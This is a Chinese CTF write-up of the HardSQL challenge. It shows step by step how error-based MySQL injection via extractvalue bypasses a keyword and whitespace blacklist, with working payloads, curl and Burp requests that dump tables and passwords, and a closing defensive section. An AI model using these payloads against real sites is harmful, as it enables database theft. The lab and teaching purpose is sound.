---
title: "【web】 极客大挑战2019-HardSQL 报错注入绕过黑名单"
date: 2026-12-28 13:40:00
tags:
  - CTF
  - SQL注入
  - 报错注入
  - WAF绕过
  - extractvalue
categories: buuctf-CTF-web
---

# [极客大挑战 2019] HardSQL — Writeup

## 一、题目信息

| 项目 | 内容 |
|---|---|
| 题目来源 | 极客大挑战 2019（本题打的是 CTF2 镜像，Imported from BUUCTF/CTFd #702） |
| 题目名称 | HardSQL |
| 分类 | WEB / SQL注入 / 报错注入、WEB / SQL注入 / WAF绕过注入 |
| 难度 | 简单（1 分，1460 人解出） |
| 考点 | 单引号字符型注入 → 黑名单 WAF 的"语法构件重组"（括号省空格 / `like` 代 `=` / `or` 代 `and`）→ `extractvalue` 报错注入 → 32 字节截断后的分段拼接 |
| 靶机地址 | `https://xxxx.env.ctf2.wetolink.com/`（动态，带倒计时） |
| 入口 | `GET /check.php?username=&password=`（表单 `method="GET"`，注入点在 `username`） |
| 工具 | 浏览器地址栏 / curl.exe（PowerShell）/ Burp Suite |

## 二、考点判断

首页就一个登录框，没有任何提示文本：

```
用户名： [        ]
密  码： [        ]
        [ 登录 ]
```

页面文案是"没错，又是我，这群该死的黑客竟然如此厉害，所以我回去爆肝 SQL 注入，这次，再也没有人能拿到我的 flag 了！"——出题人明说了这题的主题是**注入防御**，所以不要指望"万能密码一发入魂"，要当黑名单绕过题做。

三条判断依据：

1. 表单 `action="check.php" method="GET"`，两个参数 `username`、`password` → 典型的 `where username='$u' and password='$p'` 拼接。
2. 随便输一个 `'` 会报 SQL 语法错 → 存在注入、单引号闭合。
3. 经典万能密码 `admin' or 1=1#` 不生效 → 说明**空格、`=`、`or/and` 至少有一个被拦**，需要拆开逐个试。

从复现结果反推出来的黑名单：

| 被拦 | 是否被拦 | 依据 |
|---|---|---|
| 所有空白（`%20` `%09` `%0a` `%a0`、`/**/`） | 拦 | `or 1=1` 直接失败，只能用 `or(1)` 括号写法 |
| `=` | 拦 | 只能用 `where(x)like(y)` |
| `and` | 拦 | 只能用 `or` |
| `union` `sleep` `substr` `ascii` | 拦 | 常见绕过函数被点名封杀 |
| `or` | **不拦** | 本解法的核心缝隙 |
| `select` `from` `where` `like` `left` `right` `replace` `extractvalue` `concat` | **不拦** | 全套 payload 都靠它们 |
| `#`（原样） | 拦/失效 | URL 里必须写 `%23` |

一句话概括这题：**不是"绕" WAF，而是用没被封的语法构件，把等价 SQL 重新拼一遍。**

## 三、复现实录（六发打完）

### 第 1 发：确认闭合方式与 `or` 可用

```
GET /check.php?username=admin%27or(1)%23&password=1
```

回显：

```
Login Success!!

GO TO WORK, GET MARRIED
HAVE SOME KIDS, PAY YOUR TAXES
```

后端拼接后实际执行的是：

```sql
select * from users where username='admin'or(1)#' and password='1'
--                          └──────┘└ 后半段被 # 注释掉
-- 等价于: where username='admin' OR (1) → 恒真
```

这一发同时验证四件事，缺一不可：

| 验证项 | 结论 |
|---|---|
| 单引号闭合 | 成立（`'` 之后能接自己的语法） |
| `or` 是否被拦 | 没拦 → 后面所有 payload 都可以用 `or(` 起头 |
| `()` 能否代替空格 | 可以（`or(1)` 里没有任何空白） |
| `%23` 是否生效 | 生效（后半段 `and password=...` 被注释掉，否则语法必错） |

> 页面下方那些 `GO TO WORK, GET MARRIED / HAVE SOME KIDS, PAY YOUR TAXES / WATCH YOUR TV` 是题目的**背景装饰文字**（整站固定文案），不是回显数据，别把它当成注入结果。真正的判据只有 `Login Success!!` 和报错信息。

### 第 2 发：报错注入读库名

```
GET /check.php?username=admin%27or(extractvalue(1,concat(0x7e,database())))%23&password=1
```

回显：

```
Error!
XPATH syntax error: '~geek'
```

拼接后的 SQL：

```sql
select * from users where username='admin'
  or(extractvalue(1,concat(0x7e,database())))
#' and password='1'
```

- `database()` → `geek`
- `concat(0x7e, ...)` → `~geek`，`0x7e` 是 `~` 的十六进制字面量（不占引号、不占空格）
- `extractvalue(1, '~geek')` 的第二个参数不是合法 XPath → 必然报错 → 数据被写进错误信息

**为什么必须报错注入**：`select * from users` 的结果不会回显到页面上（登录逻辑只回一个"成功/失败"），没有回显位；`union` 被拦；`substr`/`ascii` 被拦导致布尔盲注也不好走。报错注入是这个环境下最短的路。

### 第 3 发：读表名

```
GET /check.php?username=admin%27or(extractvalue(1,concat(0x7e,(select(group_concat(table_name))from(information_schema.tables)where(table_schema)like(database())))))%23&password=1
```

回显：

```
Error!
XPATH syntax error: '~H4rDsq1'
```

要点：

| 写法 | 为什么这么写 |
|---|---|
| `(select(...)from(...))` | 子查询必须套括号，否则没地方放空格 |
| `where(table_schema)like(database())` | `=` 被拦，用 `like`；括号代替空格 |
| `group_concat(table_name)` | 多行拼成一行，一次看全所有表 |

### 第 4 发：读列名

```
GET /check.php?username=admin%27or(extractvalue(1,concat(0x7e,(select(group_concat(column_name))from(information_schema.columns)where(table_name)like('H4rDsq1')))))%23&password=1
```

回显：

```
Error!
XPATH syntax error: '~id,username,password'
```

三列：`id` / `username` / `password` —— **flag 存在 `password` 列**。

> 表名 `H4rDsq1` 的大小写要按第 3 发的回显原样抄，Linux 下 `information_schema` 的大小写比较受 `lower_case_table_names` 影响，抄错就查不到。

### 第 5 发：取值（撞上 32 字节墙）

```
GET /check.php?username=admin%27or(extractvalue(1,concat(0x7e,(select(password)from(geek.H4rDsq1)))))%23&password=1
```

回显：

```
Error!
XPATH syntax error: '~CTF2{a244e2bf-0ef4-4065-9f54-a0'
```

拿到的是 **前 31 个字符**，后面被硬生生截断了。这不是 WAF 干的，是 `extractvalue` 报错信息本身的长度限制：错误串 `XPATH syntax error: '...'` 里能容纳的表达式最多 **32 字节**，扣掉哨兵 `~`，实际数据只有 31 字节，所以每次只能"看一眼窗口"。

注意 `geek.H4rDsq1` 是 `库名.表名` 限定写法，不依赖当前库，最稳。

### 第 6 发：从尾部再取一段

```
GET /check.php?username=admin%27or(extractvalue(1,concat(0x7e,(select(right(password,12))from(geek.H4rDsq1)))))%23&password=1
```

回显：

```
Error!
XPATH syntax error: '~03a9e0c5bde}'
```

`right(password,12)` 取末 12 个字符 → `03a9e0c5bde}`。

为什么取尾部而不是继续往后切：**两头对齐最快**。头部一发拿到 1~31，尾部一发拿到末 12 位，两段在中间重叠，重叠位对得上就说明拼接没错、总长也确认了。

### 过关路线回顾

```
登录框 GET check.php?username=&password=   （单引号字符型）
  │
  ├─ admin'or(1)%23                  → Login Success：闭合过、or 可用、# 要编码
  ├─ extractvalue(1,concat(0x7e,database()))                 → geek
  ├─ ...group_concat(table_name)... where(table_schema)like(database())   → H4rDsq1
  ├─ ...group_concat(column_name)... where(table_name)like('H4rDsq1')     → id,username,password
  ├─ ...select(password)from(geek.H4rDsq1)                   → 前 31 字符
  ├─ ...select(right(password,12))from(geek.H4rDsq1)         → 末 12 字符
  └─ 重叠对齐拼接                                            → flag
```

## 四、Flag 拼接算术（这题最容易糊的地方）

先把已知条件摆清楚：flag 形态是 `CTF2{` + 36 位 UUID + `}`，共 **42 字符**（5 + 36 + 1）。

| 段 | 覆盖下标 | 内容 |
|---|---|---|
| 第 5 发（`select(password)`） | 1–31 | `CTF2{a244e2bf-0ef4-4065-9f54-a0` |
| 第 6 发（`right(password,12)`） | 31–42 | `03a9e0c5bde}` |

**重叠位校验**：第 31 位，前一发是 `0`（`...9f54-a0` 的末位），后一发是 `0`（`03a9e0c5bde}` 的首位）—— 对上，说明两段确实咬合在同一位置，可以放心拼。

拼起来：

```
1–31 : CTF2{a244e2bf-0ef4-4065-9f54-a0
32–42:                              3a9e0c5bde}
      ------------------------------------
       CTF2{a244e2bf-0ef4-4065-9f54-a03a9e0c5bde}
```

再按 UUID 结构自检一遍：`a244e2bf`(8) - `0ef4`(4) - `4065`(4) - `9f54`(4) - `a03a9e0c5bde`(12)，每段长度都对上，且末段 12 位 = `a` + 尾段的前 11 位（`03a9e0c5bde`），与第 6 发完全一致。**两段互相印证，才敢说这是真 flag。**

如果 flag 更长（一段接一段不够用），补中间窗口用嵌套 `left/right`：

```sql
right(left(password,40),21)   -- 取第 20~40 个字符：先砍到前 40，再从右取 21
```

或用 `replace` 抹掉已知部分：

```sql
select(replace(password,left(password,20),0x20))   -- 前 20 个字符替换成空格，剩下的全露出来
```

> 想省事可以先查总长：`select(length(password))` → 一次就能知道该切几段，不用拼到一半才反推。

## 五、完整直通命令

```powershell
$b = 'https://rfhs4ydcz66aust2zfrf6fkuui.env.ctf2.wetolink.com/check.php'

# 1 确认闭合 + or 可用
curl.exe -s "$b`?username=admin%27or(1)%23&password=1"

# 2 库名
curl.exe -s "$b`?username=admin%27or(extractvalue(1,concat(0x7e,database())))%23&password=1"

# 3 表名
curl.exe -s "$b`?username=admin%27or(extractvalue(1,concat(0x7e,(select(group_concat(table_name))from(information_schema.tables)where(table_schema)like(database())))))%23&password=1"

# 4 列名
curl.exe -s "$b`?username=admin%27or(extractvalue(1,concat(0x7e,(select(group_concat(column_name))from(information_schema.columns)where(table_name)like('H4rDsq1')))))%23&password=1"

# 5 数据头段
curl.exe -s "$b`?username=admin%27or(extractvalue(1,concat(0x7e,(select(password)from(geek.H4rDsq1)))))%23&password=1"

# 6 数据尾段
curl.exe -s "$b`?username=admin%27or(extractvalue(1,concat(0x7e,(select(right(password,12))from(geek.H4rDsq1)))))%23&password=1"
```

只想要回显里的数据时，用正则截一下省得看整页 HTML：

```powershell
$r = curl.exe -s "$b`?username=admin%27or(extractvalue(1,concat(0x7e,(select(password)from(geek.H4rDsq1)))))%23&password=1"
[regex]::Match(($r -join ''), "XPATH syntax error: '~([^']*)'").Groups[1].Value
```

Burp Repeater 里的原始请求：

```http
GET /check.php?username=admin%27or(extractvalue(1,concat(0x7e,database())))%23&password=1 HTTP/1.1
Host: <靶机地址>
User-Agent: Mozilla/5.0
Accept: text/html
```

判读表：

| 回显 | 含义 | 下一步 |
|---|---|---|
| `Login Success!!` | 条件为真 | 第 1 发属探路，取据要靠报错注入 |
| `XPATH syntax error: '~xxx'` | 报错注入生效，`~` 之后即数据 | 按 库→表→列→值 顺序 dump |
| 报错里数据明显断在半截 | `extractvalue` 32 字节上限 | 换 `right()`/窗口函数补段 |
| 固定长度的一页提示 | 撞黑名单 | 回查是哪个字符/关键词，换等价写法 |
| `You have an error in your SQL syntax` | 进了 SQL 但语句错 | 查括号配对、`%23` 是否生效 |
| `XPATH syntax error: '~'` | 子查询返回 NULL | 表名/列名拼错，回去核对大小写 |

## 六、踩坑记录

| 现象 | 原因 | 解决 |
|---|---|---|
| 万能密码 `admin' or 1=1#` 没反应 | 空格 + `=` + `and` 全在黑名单里，一次撞三面墙 | 拆开：`or(1)` 省空格、`like` 代 `=`、`or` 代 `and` |
| 地址栏输入 `#` 后整段失效 | `#` 是 URL 片段标识符，后面内容不发给服务端 | 写 `%23`；Burp 里也要用 `%23` |
| 以为 `extractvalue` 被 WAF 截断 | 32 字节是函数报错信息本身的长度限制 | 用 `right()`、嵌套 `left/right`、`replace()` 分段取 |
| 把 `GO TO WORK, GET MARRIED` 当成回显 | 那是整站的背景装饰文案 | 只认 `Login Success!!` 和 `XPATH syntax error` |
| 表名 `H4rDsq1` 查不到列 | 大小写与回显不一致 | 严格按第 3 发回显原样抄 |
| `password` 列一次只出 31 字符 | 同上，32 字节含哨兵 | 头尾两段 + 重叠位对齐 |
| 两次结果拼不上 | 窗口下标算错或没做重叠校验 | 先 `select(length(password))`，再按区间切，必有重叠 |

## 七、细节知识点

### 1. 字符型注入的"闭合 + 注释"骨架

后端（推测）为：

```php
$sql = "select * from users where username='$username' and password='$password'";
```

注入后：

```
username='admin' or (expr) #' and password='1'
                 ↑          ↑
              闭合处      注释掉剩余部分
```

- 闭合用 `'`；注释在本环境里只有 `%23` 可靠（`-- ` 需要空格，空格被拦；`--` 无空格不成立）。
- 所以任何 payload 都长成：`admin'` + 表达式 + `%23`。

### 2. 黑名单 WAF 的本质缺陷：语法构件是可以互换的

| 被禁的构件 | 等价替代 | 关键点 |
|---|---|---|
| 空格 | `()` | 括号本身承担分隔作用，`select(x)from(y)where(z)like(w)` 与带空格的写法等价 |
| `=` | `like` / `regexp` | `like` 支持通配但也可精确比较；`regexp` 更灵活 |
| `and` | `or` / `^` | 逻辑上不等价，但在"让右边求值"这一目的下可互换 |
| `substr` `mid` | `left` / `right` | 嵌套即可切任意窗口：`right(left(s,40),21)` |
| `ascii` `substr` 盲注 | 报错注入 | 换整条技术路线，不跟黑名单硬碰 |

这就是黑名单式防护的通病：**封的是"名字"，而 SQL 是有一套等价语法的语言**。只要漏一个同义构件（本题是 `or`、`like`、`left/right`），防线就直接被绕开。

### 3. 报错注入原理（extractvalue / updatexml）

```sql
extractvalue(1, concat(0x7e, 数据))    -- 第二参数若是非法 XPath → 报错并回显该参数
updatexml(1, concat(0x7e, 数据), 1)    -- 同上，第二参数为 XPath
```

- 第一个参数 `1` 是"合法的 XML 片段"占位（`extractvalue` 要求第一个参数可解析为 XML）；
- `0x7e`（`~`）是**哨兵**，`~` 在正常数据里几乎不出现，回显里看到 `~` 就知道数据从这儿开始；
- 报错文本形如 `XPATH syntax error: '~数据'`，**数据被数据库自己打印出来**。

三个必须知道的限制：

1. **单次约 32 字节**（含哨兵），这是本题要分段的原因；
2. 子查询必须是**标量**（一行一列），所以取多行要 `group_concat`，取整串要 `select(password)` 而不是 `select *`；
3. `updatexml` 与 `extractvalue` 在 MySQL 5.1+ 可用，5.7 之后同样有效；MySQL 8 对 XML 函数行为有差异，靶场里以实测为准。

### 4. 32 字节窗口的三种取法

| 手法 | 写法 | 适用 |
|---|---|---|
| 头段 | `select(password)` | 首次侦察，拿前 31 |
| 尾段 | `select(right(password,12))` | 与头段对齐，确认总长与尾部标志 |
| 任意窗口 | `select(right(left(password,40),21))` | 补中间空洞，不依赖 `substr` |
| 抹除已知 | `select(replace(password,left(password,20),0x20))` | 已知前缀时最直观 |

拼接纪律：**相邻两段必须有重叠，重叠位一致才拼**。本题重叠位是第 31 位的 `0`，对上之后才敢下结论。

### 5. `or` 在这里不是"逻辑判断"，是"求值触发器"

```sql
where username='admin' or (extractvalue(...))
```

`username='admin'` 为假 → MySQL 必须去求右边 → `extractvalue` 执行 → 报错。

如果左边为真（比如 `username='admin'` 恰好命中），MySQL 可能短路不求右边，那你就什么都看不到。所以这里故意用 `admin'`（一个大概率查不到的行）来"逼"它算右边。这是报错注入里一个很容易忽略的细节：**你的注入条件最好是假，才能保证报错函数被求值**。

### 6. `group_concat` 的两个默认值

- 分隔符默认是 `,`（本题回显 `id,username,password` 就是它）；
- 默认长度 `group_concat_max_len = 1024`，超了会静默截断。数据短时不触发，但"回显看着少了一截"时先查这个变量。

### 7. 防御视角

| 问题 | 正确做法 |
|---|---|
| SQL 拼接 | 参数化查询（PDO/预编译），参数永远不进 SQL 文本 |
| 报错回显 | 线上关闭 `display_errors`，统一错误页；错误细节只进日志 |
| 黑名单 WAF | 只能缓解；真正的边界是参数化 + 最小权限 |
| 数据库权限 | 业务账号不给 `information_schema` 全读、不给跨库访问，`geek.H4rDsq1` 这种跨库写法就失效 |
| 表/列命名 | 敏感数据不放在 `password` 这类语义直白的列里，且口令必须哈希存储（本例明文，等于一泄露就是灾难） |

## 八、Flag

```
CTF2{a244e2bf-0ef4-4065-9f54-a03a9e0c5bde}
```

（由第 5 发头段 + 第 6 发尾段按第 31 位重叠对齐拼成，UUID 8-4-4-4-12 分段自检通过）

---

## 附录 A：URL 编码对照

| 原文 | 编码 | 说明 |
|---|---|---|
| `'` | `%27` | 单引号，闭合用 |
| `#` | `%23` | 注释符，必须编码，否则被当 URL 锚点 |
| `(` `)` | 可原样 | 括号在 URL 里合法，也可 `%28` `%29` |
| 空格 | 不能出现 | 一律用括号替代 |
| `=` | 不能出现 | 用 `like` 替代 |

## 附录 B：六发请求一览

| 序 | 目的 | 关键片段 | 回显 |
|---|---|---|---|
| 1 | 闭合/`or` 可用 | `admin%27or(1)%23` | `Login Success!!` |
| 2 | 库名 | `database()` | `~geek` |
| 3 | 表名 | `group_concat(table_name)…like(database())` | `~H4rDsq1` |
| 4 | 列名 | `group_concat(column_name)…like('H4rDsq1')` | `~id,username,password` |
| 5 | 数据头段 | `select(password)from(geek.H4rDsq1)` | `~CTF2{a244e2bf-0ef4-4065-9f54-a0` |
| 6 | 数据尾段 | `select(right(password,12))from(geek.H4rDsq1)` | `~03a9e0c5bde}` |
